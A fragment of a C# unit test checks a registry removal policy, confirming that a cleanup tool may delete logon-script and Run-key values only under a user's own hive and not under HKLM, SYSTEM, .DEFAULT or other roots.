        [InlineData("HKU", Sid + @"\Environment", "UserInitMprLogonScript", true)]
        [InlineData("HKCU", @"Environment", "UserInitMprLogonScript", true)]
        [InlineData("HKU", Sid + @"\Software\Microsoft\Windows\CurrentVersion\Run", "x", true)]
        [InlineData("HKU", Sid + @"\Environment", "Path", false)]
        [InlineData("HKLM", @"Environment", "UserInitMprLogonScript", false)]
        [InlineData("HKU", @"S-1-5-18\Environment", "UserInitMprLogonScript", false)]
        [InlineData("HKU", Sid + @"_Classes\Environment", "UserInitMprLogonScript", false)]
        [InlineData("HKU", @".DEFAULT\Software\Microsoft\Windows\CurrentVersion\Run", "x", false)]
        [InlineData("HKU", Sid + @"\Software\Microsoft\Windows\CurrentVersion\RunServices", "x", false)]
        public void UserHiveRemovalOnlyAtAllowedRoots(string hive, string key, string value, bool expected)
            => Assert.Equal(expected, RegistryRemovalPolicy.ValueRemovalAllowed(hive, key, value, out _));
    }
}
